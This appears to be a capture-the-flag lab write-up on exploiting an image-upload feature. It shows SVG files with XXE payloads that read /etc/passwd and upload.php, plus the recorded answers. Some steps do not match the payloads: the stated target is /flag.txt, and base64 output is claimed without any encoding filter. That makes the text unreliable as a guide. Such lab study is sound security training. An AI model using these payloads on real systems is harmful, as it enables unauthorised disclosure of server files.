---
order: 8
---

We have two questions in this section

![[Pasted image 20261214234317.png]]

ok, I think the suitable attack to use is to upload svg img with xxe exploit to read /flag.txt file

this is the content of the file I'll try to upload

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg>&xxe;</svg>
```

![[upload.jpg]]

then I visited it in profile to see if our payload excuted

![[flag.jpg]]

the answer is: <span style="color:yellow; font-size:20px;">HTB{my_1m4635_4r3_l37h4l}</span> 



---
---
---
---


![[Pasted image 20261215002910.png]]

I want to read source of a php file so I will try to get them in different format to make sure that the application won't execute, it just will disclose the content.

I used this payload

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file://upload.php"> ]>
<svg>&xxe;</svg>
```

we got the source code base64 encoded after file successfully uploaded

![[Pasted image 20261215004342.png]]

I decoded this base64 and got source code

![[Pasted image 20261215004802.png]]

the answer is: <span style="color:yellow; font-size:20px;">./images/</span> 